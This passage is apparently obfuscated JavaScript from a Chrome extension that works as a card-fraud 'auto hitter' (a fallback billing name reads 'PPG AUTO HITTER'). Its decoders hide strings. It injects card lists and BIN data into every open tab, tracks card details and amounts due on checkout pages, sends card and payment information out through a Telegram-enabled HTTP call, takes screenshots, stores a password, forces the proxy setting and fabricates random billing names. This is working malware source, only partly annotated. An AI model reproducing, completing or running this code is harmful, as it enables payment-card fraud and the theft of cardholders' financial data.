    ["oMWfhm"]: 1,
    ["JirDfB"]: 2,
    ["JwCZWE"]: 1,
  },
  callback,
  arg_5_2,
  arg_6_2,
  arg_7_2,
) {
  if (!arg_5_2) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
     */
    arg_5_2 = function (callArgumentBackup) {
      if (typeof decodedStringCache[callArgumentBackup] === "undefined") {
        return (decodedStringCache[callArgumentBackup] = callback(stringList[callArgumentBackup]));
      }
      return decodedStringCache[callArgumentBackup];
    };
  }
  if (!callback) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
     */
    callback = function (callArgumentBackup) {
      var base91Alphabet =
          'YTg4kMl6"Z|mje9W~LXy<$`bR5qG.V+QhA*poUaESH%,J!su?r3OK7IBDiN{z8^cCtP&fnF}_]#=(/;:12vw@[x)>0d',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentAgain,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentBackup || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentAgain = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentAgain |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentAgain & 255);
            callArgumentAgain >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  arg_6_2 = void 0x0;
  arg_7_2 = {
    /*
     * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes 2 arguments (callback, arg_2_4). Returns computed values.
     */
    ["2!6A/wzg"]: function (callback, arg_2_4) {
      if (!arg_2_4) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
         */
        arg_2_4 = function (callArgumentMore) {
          if (typeof decodedStringCache[callArgumentMore] === "undefined") {
            return (decodedStringCache[callArgumentMore] = callback(stringList[callArgumentMore]));
          }
          return decodedStringCache[callArgumentMore];
        };
      }
      if (!callback) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
         */
        callback = function (callArgumentMore) {
          var base91Alphabet =
              'U]fGgnADe}W^wc(hsV"aqpQtH2COr_EPyj&5R</u|MBF;vT0b=dkX%oi9LNYl{>I:#Jm6S@!K[~*z)x?4,8.3$17`+Z',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentLater,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentMore || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentLater = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentLater |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentLater & 255);
                callArgumentLater >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentLater | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        };
      }
      var [callArgumentBackup, callArgumentAgain] = computedNumber;
      chrome.tabs.query(
        {},
        /*
         * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (items). Returns computed values.
         */
        (items) => {
          items.forEach(
            /*
             * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (options). Returns computed values.
             */
            (options) => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
               */
              function forEachAction(callArgumentMore) {
                var base91Alphabet =
                    'x$XAz<VlY&`1qtr0:i[+Wh9LO~d|2b/"5s4Pu;!c]wFDRE^np7*Bg?@omUj_QC(IHGNk#JT>ef{y,=aM%v63)8ZK}S.',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentLater,
                  loopCounterNext,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentMore || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentLater = 0;
                loopCounterNext = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentLater |= lastValue << loopCounterNext;
                    loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentLater & 255);
                      callArgumentLater >>= 8;
                      loopCounterNext -= 8;
                    } while (loopCounterNext > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentLater | (lastValue << loopCounterNext)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = forEachAction(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              if (options.id !== undefined && W16S6N(options.url || "")) {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
                 */
                function forEachActionAlt(callArgumentMore) {
                  var base91Alphabet =
                      '?!z[Oj`d}wgc<q9:C7E1VeovXPY%];Df4A6IaRU|@kB*y.>ux=bi~"3L)#0lms{nFt5,hSJGTM_2WZN&+K(Hrp8^Q$/',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    callArgumentLater,
                    loopCounterNext,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentMore || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  callArgumentLater = 0;
                  loopCounterNext = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (indexofMap === -1) continue;
                    if (lastValue < 0) {
                      lastValue = indexofMap;
                    } else {
                      lastValue += indexofMap * 91;
                      callArgumentLater |= lastValue << loopCounterNext;
                      loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(callArgumentLater & 255);
                        callArgumentLater >>= 8;
                        loopCounterNext -= 8;
                      } while (loopCounterNext > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((callArgumentLater | (lastValue << loopCounterNext)) & 255);
                  }
                  return callbackFnNext(outputBytes);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                 */
                function getDecodedString(decodeFn) {
                  if (typeof decodedStringCache[decodeFn] === "undefined") {
                    return (decodedStringCache[decodeFn] = forEachActionAlt(stringList[decodeFn]));
                  }
                  return decodedStringCache[decodeFn];
                }
                chrome.tabs.sendMessage(
                  options.id,
                  {
                    ["type"]: "INJECT_DATA",
                    ["data"]: {
                      ["bin"]: callArgumentBackup,
                      ["cardList"]: callArgumentAgain,
                    },
                  },
                  /*
                   * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
                   */
                  (callArgumentMore) => {
                    /*
                     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentLater). Returns computed values.
                     */
                    function sentMessageHandler(callArgumentLater) {
                      var base91Alphabet =
                          'B/x0u:fA>J.3@]5XWSR?pg9Fz}Zl4=oOq~|<aHNy&6e*#rv"_C{,i(dc87)wt;2$U`!1%T[^MP+hYQnjLEGKmVIsDbk',
                        encodedText,
                        encodedLength,
                        outputBytes,
                        callArgumentFurther,
                        loopCounterNext,
                        lastValue,
                        charIndex;
                      encodedText = "" + (callArgumentLater || "");
                      encodedLength = encodedText.length;
                      outputBytes = [];
                      callArgumentFurther = 0;
                      loopCounterNext = 0;
                      lastValue = -1;
                      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                        if (indexofMap === -1) continue;
                        if (lastValue < 0) {
                          lastValue = indexofMap;
                        } else {
                          lastValue += indexofMap * 91;
                          callArgumentFurther |= lastValue << loopCounterNext;
                          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                          do {
                            outputBytes.push(callArgumentFurther & 255);
                            callArgumentFurther >>= 8;
                            loopCounterNext -= 8;
                          } while (loopCounterNext > 7);
                          lastValue = -1;
                        }
                      }
                      if (lastValue > -1) {
                        outputBytes.push((callArgumentFurther | (lastValue << loopCounterNext)) & 255);
                      }
                      return callbackFnNext(outputBytes);
                    }
                    /*
                     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                     */
                    function getDecodedString(decodeFn) {
                      if (typeof decodedStringCache[decodeFn] === "undefined") {
                        return (decodedStringCache[decodeFn] = sentMessageHandler(stringList[decodeFn]));
                      }
                      return decodedStringCache[decodeFn];
                    }
                    chrome.runtime.lastError ? 0x0 : 0x0;
                  },
                );
              }
            },
          );
        },
      );
    },
    ["!fJ|QIIg"]: function () {
      queryTabsConflict();
    },
    /*
     * SUMMARY: Reads and writes extension storage, then schedules delayed work and reads the system clock and notifies external webhook endpoints. Returns computed values.
     */
    ["_U^Ka]og"]: function () {
      var [callArgumentBackup] = computedNumber;
      if (callArgumentBackup !== null) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
         */
        function callbackFnBackup(callArgumentAgain) {
          var base91Alphabet =
              '|9T~z]aMP"JVGCsy+2*k={h@5B7xwX<$%`H:Reg6vq_?Q&>W,1(dKcuo4/iDf.pjA}Ln80m!^rZI;YNl)3FUES#[Otb',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentMore,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentAgain || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentMore = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentMore |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentMore & 255);
                callArgumentMore >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        let carddetailsMap = map["XW$|"](callArgumentBackup) || {},
          cardDetails = carddetailsMap.cardDetails,
          paymentinfoMap = carddetailsMap.paymentInfo || {};
        if (carddetailsMap.hitSent) {
          return;
        }
        if (!carddetailsMap.lastValidAmount && paymentinfoMap.amountDue) {
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
           */
          function callbackFnAgain(callArgumentAgain) {
            var base91Alphabet =
                '1/]zTK_3Vi#t0"ous5$IErvX9{*@pYH=!n2C~b?;&c:ARklqP`S<N>g.JOf7+WDBm[LM^j|d(}Zh6Q)U,FyG4%a8wex',
              encodedText,
              encodedLength,
              outputBytes,
              callArgumentMore,
              loopCounterNext,
              lastValue,
              charIndex;
            encodedText = "" + (callArgumentAgain || "");
            encodedLength = encodedText.length;
            outputBytes = [];
            callArgumentMore = 0;
            loopCounterNext = 0;
            lastValue = -1;
            for (charIndex = 0; charIndex < encodedLength; charIndex++) {
              var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
              if (indexofMap === -1) continue;
              if (lastValue < 0) {
                lastValue = indexofMap;
              } else {
                lastValue += indexofMap * 91;
                callArgumentMore |= lastValue << loopCounterNext;
                loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                do {
                  outputBytes.push(callArgumentMore & 255);
                  callArgumentMore >>= 8;
                  loopCounterNext -= 8;
                } while (loopCounterNext > 7);
                lastValue = -1;
              }
            }
            if (lastValue > -1) {
              outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
            }
            return callbackFnNext(outputBytes);
          }
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
           */
          function getDecodedString(decodeFn) {
            if (typeof decodedStringCache[decodeFn] === "undefined") {
              return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
            }
            return decodedStringCache[decodeFn];
          }
          carddetailsMap.lastValidAmount = paymentinfoMap.amountDue;
        }
        chrome.storage.local.get(
          ["telegramEnabled", "screenshotEnabled"],
          /*
           * SUMMARY: Schedules delayed work, then reads the system clock and notifies external webhook endpoints. Takes one argument (buildTelegramEnabledScreenshotEnabled). Returns computed values.
           */
          (buildTelegramEnabledScreenshotEnabled) => {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
             */
            function callbackFnAgain(callArgumentAgain) {
              var base91Alphabet =
                  'L{16#T97E@JH>"&_K^oCD}<5)/ue+W*3ZcqU[b~iyp(az0BvOA$x,2MV?8N=.j!FdS`nf]4sRw:G%I|QX;khlmtPgYr',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentMore,
                loopCounterNext,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentAgain || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentMore = 0;
              loopCounterNext = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentMore |= lastValue << loopCounterNext;
                  loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentMore & 255);
                    callArgumentMore >>= 8;
                    loopCounterNext -= 8;
                  } while (loopCounterNext > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            const telegramenabledMap = buildTelegramEnabledScreenshotEnabled.telegramEnabled !== false,
              screenshotenabledMap = buildTelegramEnabledScreenshotEnabled.screenshotEnabled !== false;
            if (paymentinfoMap.amountDue === null || paymentinfoMap.amountDue === undefined) {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
               */
              function callbackFnMore(callArgumentAgain) {
                var base91Alphabet =
                    'ZmbAfoNjslBdPgTXpYMRqLtFaCDeJrHUnSGk:_cKiE"y>Q(9I;V%W@O=63<~.|[)x0w7!&/4?]*58}$+,v`2{1z#^uh',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentMore,
                  loopCounterNext,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentAgain || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentMore = 0;
                loopCounterNext = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentMore |= lastValue << loopCounterNext;
                    loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentMore & 255);
                      callArgumentMore >>= 8;
                      loopCounterNext -= 8;
                    } while (loopCounterNext > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = callbackFnMore(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              paymentinfoMap.amountDue = carddetailsMap.lastValidAmount;
            }
            carddetailsMap.hitSent = true;
            map.set(callArgumentBackup, carddetailsMap);
            telegramenabledMap && keywordTagAlt && callArgumentNext && cardDetails
              ? issueHttpRequestNext(cardDetails, paymentinfoMap)
              : 0x0;
            if (screenshotenabledMap) {
              const nowMap = Date.now();
              /* 1500 => delay in milliseconds */
              nowMap - loopCounter >= loopCounterAlt
                ? ((loopCounter = nowMap),
                  setTimeout(() => {
                    loadFromLocalStoreScreenshotnameformat(callArgumentBackup);
                  }, 0x5dc))
                : 0x0;
            } else {
            }
            if (cardDetails && Object.keys(paymentinfoMap).length > 0) {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
               */
              function callbackFnMore(callArgumentAgain) {
                var base91Alphabet =
                    'mH<CxR?y]Nzc#BM[bK>W,;G7*`{v5lZdD8fXUu/=&2aeQ"1g+oPOh.3S0wnLj)T9s@V~^!%ikrp|4EIFq6J_tA$Y:}(',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentMore,
                  loopCounterNext,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentAgain || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentMore = 0;
                loopCounterNext = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentMore |= lastValue << loopCounterNext;
                    loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentMore & 255);
                      callArgumentMore >>= 8;
                      loopCounterNext -= 8;
                    } while (loopCounterNext > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = callbackFnMore(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              loadFromLocalStorePaymenthistory(cardDetails, {
                ...paymentinfoMap,
                ["amountDue"]: paymentinfoMap.amountDue || carddetailsMap.lastValidAmount,
              });
            }
            carddetailsMap.cardDetails = undefined;
            carddetailsMap.paymentInfo = undefined;
            carddetailsMap.lastValidAmount = undefined;
            map.set(callArgumentBackup, carddetailsMap);
          },
        );
      }
    },
    /*
     * SUMMARY: Runs a block of module logic. Takes 2 arguments (callback, arg_2_5). Returns computed values.
     */
    ["i?I6FBhg"]: function (callback, arg_2_5) {
      if (!arg_2_5) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
         */
        arg_2_5 = function (callArgumentBackup) {
          if (typeof decodedStringCache[callArgumentBackup] === "undefined") {
            return (decodedStringCache[callArgumentBackup] = callback(stringList[callArgumentBackup]));
          }
          return decodedStringCache[callArgumentBackup];
        };
      }
      if (!callback) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
         */
        callback = function (callArgumentBackup) {
          var base91Alphabet =
              '(BEtsRbPNMUpihJWrG#Zf1oz:<9TXc)n7~L*2Ow_`?Iv{YDHk}qA3CuK|"%0S,x+/;[e.8d]4aVygmFl@5>$j&6^!Q=',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentAgain,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentBackup || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentAgain = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentAgain |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentAgain & 255);
                callArgumentAgain >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        };
      }
      chrome[":O_ZE[Y"]["+W$|W#]Hq<"].set(
        {
          ["value"]: {
            ["mode"]: "direct",
          },
          ["scope"]: "regular",
        },
        () => {},
      );
      helper_2();
    },
    /*
     * SUMMARY: Runs a block of module logic. Takes 2 arguments (callback, arg_2_6). Returns computed values.
     */
    ["jqM|@}HT"]: function (callback, arg_2_6) {
      if (!arg_2_6) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
         */
        arg_2_6 = function (callArgumentMore) {
          if (typeof decodedStringCache[callArgumentMore] === "undefined") {
            return (decodedStringCache[callArgumentMore] = callback(stringList[callArgumentMore]));
          }
          return decodedStringCache[callArgumentMore];
        };
      }
      if (!callback) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
         */
        callback = function (callArgumentMore) {
          var base91Alphabet =
              'NCs4)^FH]tTm0.%o5Jd"WrBAiZ+VG~qID6>M;X2vc#U<,l8h:RS@PKYn}upfx3{|kEgQaO9Lwj[e!&/71$*=y_?`z(b',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentLater,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentMore || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentLater = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentLater |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentLater & 255);
                callArgumentLater >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentLater | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        };
      }
      var [callArgumentBackup, callArgumentAgain] = computedNumber;
      callArgumentSecond = {
        ["&I@78/5==L"]: callArgumentBackup,
        ["password"]: callArgumentAgain,
      };
    },
    /*
     * SUMMARY: Produces random values. Returns computed values.
     */
    ["ut[3E8uT"]: function () {
      var [callbackFnBackup] = computedNumber;
      console['p,"Z']('r4b(P_vxN<`OOgA5HS="e#]HC3a6,v+bO*yVMB)[}NNXk4jS[?=h92V2g');
      try {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
         */
        function callbackFnAgain(callArgumentBackup) {
          var base91Alphabet =
              'h~GldMqA|7wi6ezp$KP)kV>]/Hf8{y@JNT!^(nrO.B9Cg,a&%0*;[5mxsoc<?IjbD_4#}3FZR:WQuEtY1v=2"`SXUL+',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentAgain,
            loopCounterVariant,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentBackup || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentAgain = 0;
          loopCounterVariant = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentAgain |= lastValue << loopCounterVariant;
              loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentAgain & 255);
                callArgumentAgain >>= 8;
                loopCounterVariant -= 8;
              } while (loopCounterVariant > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        const stringListAlt = [
            "T,LIG",
            "Michael",
            "David",
            "Robert",
            "James",
            "Emma",
            "Olivia",
            "Ava",
            "Isabella",
            "Sophia",
          ],
          stringListNext = [
            "Smith",
            "Johnson",
            "Williams",
            "Brown",
            "Jones",
            "Miller",
            "Davis",
            "Garcia",
            "Rodriguez",
            "Wilson",
          ],
          floorMap = stringListAlt[Math.floor(Math.random() * stringListAlt.length)],
          loopCounterNext = stringListNext[Math.floor(Math.random() * stringListNext.length)],
          joinedText = "" + floorMap + " " + loopCounterNext;
        callbackFnBackup({
          ["billingName"]: joinedText,
        });
      } catch (caughtError) {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
         */
        function callbackFnAgain(callArgumentBackup) {
          var base91Alphabet =
              '4DOUCYonT"FEd6LZia9|l;5?R<[Pqp/rf2y+8X%]#bIxQ0cwz*H@v.)W^`31ge_tB>!SM$u{J&(A:=jk7~NKG}Vh,ms',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentAgain,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentBackup || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentAgain = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentAgain |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentAgain & 255);
                callArgumentAgain >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        console["fOK/,1Y"]("r4b(P_vxN<`OOg.R2O]I#`o+aC1Fqr6Uv<;uuf?+R|", caughtError);
        callbackFnBackup({
          ["billingName"]: "PPG AUTO HITTER",
        });
      }
      return true;
    },
  };
  if (arg_2_3 === "E?RAIc`NIC3pT") {
    computedNumber = [];
  }
  if (arg_2_3 === "{^WK3Nqovc<_T") {
    /*
     * SUMMARY: Runs a block of module logic. Returns computed values.
     */
    function getDecodedString() {
      var callArgumentBackup = function (...callArgumentMore) {
          computedNumber = callArgumentMore;
          return arg_7_2[callArgumentFifth].apply(this);
        },
        callArgumentAgain;
      callArgumentAgain = callArgumentOther[callArgumentFifth];
      if (callArgumentAgain) {
        callbackFnExtra(callArgumentBackup, callArgumentAgain);
      }
      return callArgumentBackup;
    }
    arg_6_2 = objectOutcome[callArgumentFifth] || (objectOutcome[callArgumentFifth] = getDecodedString());
  } else {
    arg_6_2 = arg_7_2[callArgumentFifth]();
  }
  return arg_3_3 === "E41l~}MHsXG|T"
    ? {
        ['"pvh.p(jOZefT']: arg_6_2,
      }
    : arg_6_2;
}
// ── function: data: "value", "configurable" ──
/*
 * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentFifth, destructured). Returns computed values.
 */
function callbackFnExtra(callArgumentFifth, callArgumentOther = 1) {
  /*
   * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
   */
